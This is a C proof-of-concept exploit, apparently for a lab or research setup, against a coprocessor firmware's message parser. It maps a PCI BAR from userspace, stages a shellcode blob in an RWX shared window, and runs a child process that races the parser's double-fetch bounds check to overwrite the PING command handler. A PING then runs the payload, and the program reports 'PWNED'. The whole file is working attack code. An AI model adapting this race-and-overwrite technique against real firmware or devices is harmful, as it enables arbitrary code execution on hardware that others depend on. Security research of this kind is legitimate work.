/*
 * coexp.c - throwaway Bug 1 proof (NOT shipped).
 *
 * x86 userspace that maps the BAR directly (no kernel driver), stages the
 * payload in the RWX shared window and then races the model parser's double
 * fetch (Bug 1): a child hammers the node slots while the firmware parses, so
 * a slot that passed the bounds check reads back out of range at the store and
 * overwrites cmd_table[MSG_PING]. A PING then runs our code, which raises
 * XCTL.status - i.e. the coprocessor executed it.
 */
#define _GNU_SOURCE
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <fcntl.h>
#include <unistd.h>
#include <dirent.h>
#include <time.h>
#include <sys/mman.h>
#include <sys/mount.h>
#include <sys/wait.h>
#include <sys/prctl.h>
#include <signal.h>

#include "mbox.h"
#include "nim.h"
#include "payload_abi.h"
#include "payload_blob.h"

#define RACE_NODES  0x20000u                           /* nodes per model == race windows */
#define RACE_NOFF   0x100000u                     /* data-area offset of the node vector */
#define RACE_TRIES  200
#define SLOT_GOOD   0u
#define SLOT_BAD    (FW_MAX_OBJECTS + MSG_PING)

static volatile unsigned char *R;
static volatile struct mbox_ctrl *C;
static volatile struct mbox_msg *H2C, *C2H;
static uint32_t c2h_head;
static void bar(void) { __sync_synchronize(); }

static void h2c_push(const struct mbox_msg *m)
{
	uint32_t t = C->h2c.tail;
	H2C[t & (MBOX_RING_SLOTS - 1)] = *m;
	bar();
	C->h2c.tail = t + 1;
}
static int c2h_pop(struct mbox_msg *out, int spins)
{
	while (spins-- > 0) {
		bar();
		if (c2h_head != C->c2h.tail) {
			*out = C2H[c2h_head & (MBOX_RING_SLOTS - 1)];
			bar();
			/* publish the head: the firmware's c2h_push() blocks once
			 * MBOX_RING_SLOTS messages are unacknowledged, which wedged
			 * it on the 33rd reply (attempt 17 of the race) */
			C->c2h.head = ++c2h_head;
			return 0;
		}
		usleep(1000);
	}
	return -1;
}
static int map_bar(void)
{
	const char *base = "/sys/bus/pci/devices";
	DIR *d = opendir(base); struct dirent *e; char path[512]; int fd = -1;
	if (!d) return -1;
	while ((e = readdir(d))) {
		unsigned ven = 0, dev = 0; FILE *f;
		if (e->d_name[0] == '.') continue;
		snprintf(path, sizeof(path), "%s/%s/vendor", base, e->d_name);
		if ((f = fopen(path, "r"))) { if (fscanf(f, "%x", &ven) != 1) ven = 0; fclose(f); }
		snprintf(path, sizeof(path), "%s/%s/device", base, e->d_name);
		if ((f = fopen(path, "r"))) { if (fscanf(f, "%x", &dev) != 1) dev = 0; fclose(f); }
		if (ven != IVSHMEM_VENDOR_ID || dev != IVSHMEM_DEVICE_ID) continue;
		snprintf(path, sizeof(path), "%s/%s/resource2", base, e->d_name);
		fd = open(path, O_RDWR); break;
	}
	closedir(d);
	if (fd < 0) return -1;
	void *p = mmap(NULL, MBOX_REGION_SIZE, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
	close(fd);
	if (p == MAP_FAILED) return -1;
	R = p; C = (void *)(R + MBOX_CTRL_OFF);
	H2C = (void *)(R + MBOX_H2C_OFF); C2H = (void *)(R + MBOX_C2H_OFF);
	return 0;
}

int main(void)
{
	struct mbox_msg m;
	unsigned char *data;

	mount("proc", "/proc", "proc", 0, NULL);
	mount("sysfs", "/sys", "sysfs", 0, NULL);
	if (map_bar()) { dprintf(1, "COEXP: no BAR\n"); for (;;) pause(); }

	C->h2c.head = C->h2c.tail = 0; C->c2h.head = C->c2h.tail = 0;
	C->model_len = 0; C->abi_version = MBOX_ABI_VERSION; bar();
	C->magic = MBOX_MAGIC; c2h_head = 0;
	while (!C->fw_ready) bar();
	dprintf(1, "COEXP: fw online\n");

	data = (unsigned char *)R + MBOX_DATA_OFF;

	/* stage the payload in the RWX shared window */
	memcpy(data + FW_SHELLCODE_OFF, payload_blob, sizeof(payload_blob));

	/* racing model: every node is valid as written (slot 0) and every node's
	 * value is the payload address; a child flips the slots out of range */
	{
		struct nim_header *h = (struct nim_header *)data;
		struct nim_node *n = (struct nim_node *)(data + RACE_NOFF);
		memset(data, 0, sizeof(*h));
		h->magic = NIM_MAGIC; h->version = NIM_VERSION;
		h->node_off = RACE_NOFF; h->node_count = RACE_NODES;
		for (uint32_t i = 0; i < RACE_NODES; i++) {
			n[i].slot = SLOT_GOOD; n[i].flags = 0;
			n[i].value = FW_SHELLCODE_ADDR;
		}
		bar();
		C->model_len = RACE_NOFF + RACE_NODES * sizeof(*n);
	}

	{
		volatile struct xctl *X = (volatile struct xctl *)(data + (XCTL_OFF - MBOX_DATA_OFF));
		volatile struct nim_node *n = (volatile struct nim_node *)(data + RACE_NOFF);
		pid_t flip;
		int att;

		X->status = XS_BOOT;
		bar();

		flip = fork();
		if (flip == 0) {
			prctl(PR_SET_PDEATHSIG, SIGKILL);
			for (;;)
				for (uint32_t i = 0; i < RACE_NODES; i++) {
					n[i].slot = SLOT_BAD;
					n[i].slot = SLOT_GOOD;
				}
		}
		if (flip < 0) { dprintf(1, "COEXP: fork failed\n"); goto out; }

		for (att = 1; att <= RACE_TRIES; att++) {
			struct timespec t0, t1;
			clock_gettime(CLOCK_MONOTONIC, &t0);
			memset(&m, 0, sizeof(m)); m.type = MSG_LOAD;
			h2c_push(&m);
			if (c2h_pop(&m, 2000) || m.type != MSG_LOADED) {
				dprintf(1, "COEXP: load failed\n");
				break;
			}
			clock_gettime(CLOCK_MONOTONIC, &t1);
			dprintf(1, "COEXP: load %d took %ld us status=%u sum=%llx dropped=%llu\n", att,
				(t1.tv_sec - t0.tv_sec) * 1000000 + (t1.tv_nsec - t0.tv_nsec) / 1000,
				m.status, (unsigned long long)m.val0, (unsigned long long)m.val1);
			/* a PING either hits the honest handler (PONG) or ours */
			memset(&m, 0, sizeof(m)); m.type = MSG_PING;
			h2c_push(&m);
			if (c2h_pop(&m, 2000)) { dprintf(1, "COEXP: ping lost\n"); break; }
			if (X->status == XS_READY) break;
		}
		kill(flip, SIGKILL);
		waitpid(flip, NULL, 0);
		dprintf(1, "COEXP: %d LOAD(s) raced\n", att);
		dprintf(1, "COEXP: payload status=0x%08x %s\n", X->status,
			X->status == XS_READY ? "PWNED" : "FAIL");
	}
out:
	for (;;) pause();
}
